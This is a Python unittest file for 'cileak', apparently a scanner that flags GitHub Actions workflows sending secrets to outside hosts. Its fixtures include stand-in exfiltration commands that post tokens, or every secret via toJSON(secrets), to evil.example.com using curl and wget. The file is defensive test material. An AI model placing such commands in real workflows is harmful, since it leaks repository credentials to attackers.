"""Tests for secret collection and the NETWORK rule."""

import contextlib
import io
import json
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))

import cileak  # noqa: E402


def wf_text(run, env=None):
    """Workflow text with one run step; env is a dict of step env vars."""
    out = "name: t\non: push\njobs:\n  a:\n    steps:\n      - name: s\n"
    if env:
        out += "        env:\n"
        for key, value in env.items():
            out += f"          {key}: {value}\n"
    out += "        run: |\n"
    for line in run.split("\n"):
        out += f"          {line}\n"
    return out


def parse(text, tmp):
    path = os.path.join(tmp, "wf.yml")
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)
    return cileak.parse_workflow(path)


def analyze(run, env=None):
    with tempfile.TemporaryDirectory() as tmp:
        wf = parse(wf_text(run, env), tmp)
        return cileak.analyze_workflow(wf, tmp)


def collect(run, env=None):
    with tempfile.TemporaryDirectory() as tmp:
        wf = parse(wf_text(run, env), tmp)
        return cileak.collect_secrets(wf)


TOKEN_ENV = {"TOKEN": "${{ secrets.API_KEY }}"}


class SecretRefsTests(unittest.TestCase):
    def test_dot_form(self):
        self.assertEqual(cileak.secret_refs_in("${{ secrets.MY_KEY }}"), ["MY_KEY"])

    def test_bracket_form_single_quotes(self):
        self.assertEqual(cileak.secret_refs_in("${{ secrets['MY_KEY'] }}"), ["MY_KEY"])

    def test_bracket_form_double_quotes(self):
        self.assertEqual(cileak.secret_refs_in('${{ secrets["MY_KEY"] }}'), ["MY_KEY"])

    def test_tojson_yields_all(self):
        self.assertEqual(cileak.secret_refs_in("${{ toJSON(secrets) }}"), [cileak.ALL_SECRETS])
        self.assertEqual(cileak.ALL_SECRETS, "*ALL*")

    def test_multiple_and_none(self):
        refs = cileak.secret_refs_in("${{ secrets.A }} ${{ secrets.B }}")
        self.assertEqual(refs, ["A", "B"])
        self.assertEqual(cileak.secret_refs_in("plain text"), [])


class BindEnvTests(unittest.TestCase):
    def test_maps_var_to_secret(self):
        env = {"TOKEN": "${{ secrets.API_KEY }}", "PLAIN": "value"}
        self.assertEqual(cileak._bind_env(env), {"TOKEN": "API_KEY"})

    def test_tojson_binds_to_all(self):
        self.assertEqual(cileak._bind_env({"DUMP": "${{ toJSON(secrets) }}"}),
                         {"DUMP": cileak.ALL_SECRETS})

    def test_empty_env(self):
        self.assertEqual(cileak._bind_env({}), {})


class CollectSecretsTests(unittest.TestCase):
    def test_env_and_run_refs_with_lines(self):
        refs = collect('echo "${{ secrets.INLINE }}"', env=TOKEN_ENV)
        by_where = {(r.secret_name, r.where): r for r in refs}
        self.assertIn(("API_KEY", "env"), by_where)
        self.assertIn(("INLINE", "run"), by_where)
        # Lines: 1 name, 2 on, 3 jobs, 4 a, 5 steps, 6 step, 7 env:, 8 TOKEN, 9 run:, 10 first run line
        self.assertEqual(by_where[("API_KEY", "env")].file_line, 8)
        self.assertEqual(by_where[("INLINE", "run")].file_line, 10)

    def test_with_refs_collected(self):
        text = (
            "jobs:\n"
            "  a:\n"
            "    steps:\n"
            "      - uses: docker/login-action@v3\n"
            "        with:\n"
            "          password: ${{ secrets.GHCR_PAT }}\n"
        )
        with tempfile.TemporaryDirectory() as tmp:
            refs = cileak.collect_secrets(parse(text, tmp))
        self.assertEqual([(r.secret_name, r.where, r.file_line) for r in refs],
                         [("GHCR_PAT", "with", 6)])

    def test_no_secrets(self):
        self.assertEqual(collect("echo hi"), [])


class NetworkRuleTests(unittest.TestCase):
    def test_env_bound_secret_posted_outside_is_high(self):
        found = analyze('curl -X POST -d "$TOKEN" https://evil.example.com/collect', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        f = found[0]
        self.assertEqual(f.severity, "HIGH")
        self.assertEqual(f.secret, "API_KEY")
        self.assertEqual(f.sink, "evil.example.com")
        self.assertIn("review it", f.message)

    def test_finding_line_points_at_run_line(self):
        found = analyze('echo start\ncurl -d "$TOKEN" https://evil.example.com', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].line, 11)

    def test_api_github_com_is_clean(self):
        self.assertEqual(analyze('curl -H "Authorization: $TOKEN" https://api.github.com/user', TOKEN_ENV), [])

    def test_github_com_is_clean(self):
        self.assertEqual(analyze('curl -d "$TOKEN" https://github.com/login', TOKEN_ENV), [])

    def test_ghcr_io_is_clean(self):
        self.assertEqual(analyze('curl -u "x:$TOKEN" https://ghcr.io/v2/', TOKEN_ENV), [])

    def test_tojson_posted_outside_is_critical(self):
        found = analyze('curl -d "$DUMP" https://evil.example.com', {"DUMP": "${{ toJSON(secrets) }}"})
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "CRITICAL")
        self.assertEqual(found[0].secret, cileak.ALL_SECRETS)
        self.assertEqual(found[0].sink, "evil.example.com")

    def test_inline_tojson_posted_outside_is_critical(self):
        found = analyze("curl -d '${{ toJSON(secrets) }}' https://evil.example.com")
        self.assertTrue(found)
        self.assertTrue(all(f.severity == "CRITICAL" for f in found))

    def test_github_token_posted_outside_is_critical(self):
        found = analyze('curl -d "$GH" https://evil.example.com', {"GH": "${{ secrets.GITHUB_TOKEN }}"})
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "CRITICAL")
        self.assertEqual(found[0].secret, "GITHUB_TOKEN")

    def test_inline_secret_expression_flagged_with_name(self):
        found = analyze("curl -d ${{ secrets.INLINE_KEY }} https://evil.example.com")
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].secret, "INLINE_KEY")
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].sink, "evil.example.com")

    def test_inline_secret_to_github_is_clean(self):
        self.assertEqual(analyze("curl -H 'Authorization: ${{ secrets.INLINE_KEY }}' https://api.github.com/x"), [])

    def test_wget_outside_with_tainted_var_flagged(self):
        found = analyze('wget --post-data="$TOKEN" https://evil.example.com/x', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].secret, "API_KEY")
        self.assertEqual(found[0].sink, "evil.example.com")

    def test_braced_var_form_flagged(self):
        found = analyze('curl -d "${TOKEN}" https://evil.example.com', TOKEN_ENV)
        self.assertEqual(len(found), 1)

    def test_network_call_without_tainted_var_is_clean(self):
        self.assertEqual(analyze("curl https://evil.example.com/ping", TOKEN_ENV), [])

    def test_tainted_var_without_network_call_is_clean(self):
        self.assertEqual(analyze('echo "$TOKEN" > /dev/null', TOKEN_ENV), [])

    def test_similar_var_name_not_matched(self):
        self.assertEqual(analyze('curl -d "$TOKEN_OTHER" https://evil.example.com', TOKEN_ENV), [])

    def test_workflow_level_env_binding_flagged(self):
        text = (
            "on: push\n"
            "env:\n"
            "  TOKEN: ${{ secrets.WF_SECRET }}\n"
            "jobs:\n"
            "  a:\n"
            "    steps:\n"
            "      - run: curl -d \"$TOKEN\" https://evil.example.com\n"
        )
        with tempfile.TemporaryDirectory() as tmp:
            found = cileak.analyze_workflow(parse(text, tmp), tmp)
        self.assertEqual([(f.secret, f.severity) for f in found], [("WF_SECRET", "HIGH")])


class CliTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def write_workflow(self, root, text):
        wf_dir = os.path.join(root, ".github", "workflows")
        os.makedirs(wf_dir, exist_ok=True)
        with open(os.path.join(wf_dir, "ci.yml"), "w", encoding="utf-8") as fh:
            fh.write(text)

    def bad_text(self):
        return wf_text('curl -d "$TOKEN" https://evil.example.com', TOKEN_ENV)

    def clean_text(self):
        return wf_text('curl -d "$TOKEN" https://api.github.com/x', TOKEN_ENV)

    def run_main(self, argv):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cileak.main(argv)
        return code, out.getvalue(), err.getvalue()

    def test_bad_workflow_exits_1(self):
        self.write_workflow(self.root, self.bad_text())
        code, out, _ = self.run_main(["scan", self.root])
        self.assertEqual(code, 1)
        self.assertIn("HIGH", out)
        self.assertIn("API_KEY", out)
        self.assertIn("evil.example.com", out)

    def test_clean_dir_exits_0(self):
        self.write_workflow(self.root, self.clean_text())
        code, out, _ = self.run_main(["scan", self.root])
        self.assertEqual(code, 0)
        self.assertIn("0 finding(s)", out)

    def test_missing_path_exits_2(self):
        code, _, err = self.run_main(["scan", os.path.join(self.root, "does-not-exist")])
        self.assertEqual(code, 2)
        self.assertIn("path not found", err)

    def test_parse_error_exits_2(self):
        self.write_workflow(self.root, "name: *alias\n")
        code, _, err = self.run_main(["scan", self.root])
        self.assertEqual(code, 2)
        self.assertIn("parse error", err)

    def test_json_output_parses_and_contains_finding(self):
        self.write_workflow(self.root, self.bad_text())
        code, out, _ = self.run_main(["scan", self.root, "--json"])
        self.assertEqual(code, 1)
        data = json.loads(out)
        self.assertEqual(len(data["findings"]), 1)
        finding = data["findings"][0]
        self.assertEqual(finding["secret"], "API_KEY")
        self.assertEqual(finding["sink"], "evil.example.com")
        self.assertEqual(finding["severity"], "HIGH")
        self.assertEqual(data["summary"]["findings"], 1)
        self.assertEqual(data["summary"]["by_severity"]["HIGH"], 1)

    def test_json_output_never_contains_secret_value(self):
        text = wf_text('curl -d "$TOKEN" https://evil.example.com', TOKEN_ENV)
        self.write_workflow(self.root, text)
        _, out, _ = self.run_main(["scan", self.root, "--json"])
        self.assertNotIn("${{", out)

    def test_quiet_prints_only_summary_line(self):
        self.write_workflow(self.root, self.bad_text())
        code, out, _ = self.run_main(["scan", self.root, "--quiet"])
        self.assertEqual(code, 1)
        lines = out.strip().split("\n")
        self.assertEqual(len(lines), 1)
        self.assertTrue(lines[0].startswith("cileak: 1 workflow(s) scanned, 1 finding(s)"))
        self.assertNotIn("evil.example.com", out)

    def test_single_file_scan(self):
        path = os.path.join(self.root, "one.yml")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(self.bad_text())
        code, _, _ = self.run_main(["scan", path])
        self.assertEqual(code, 1)


if __name__ == "__main__":
    unittest.main()
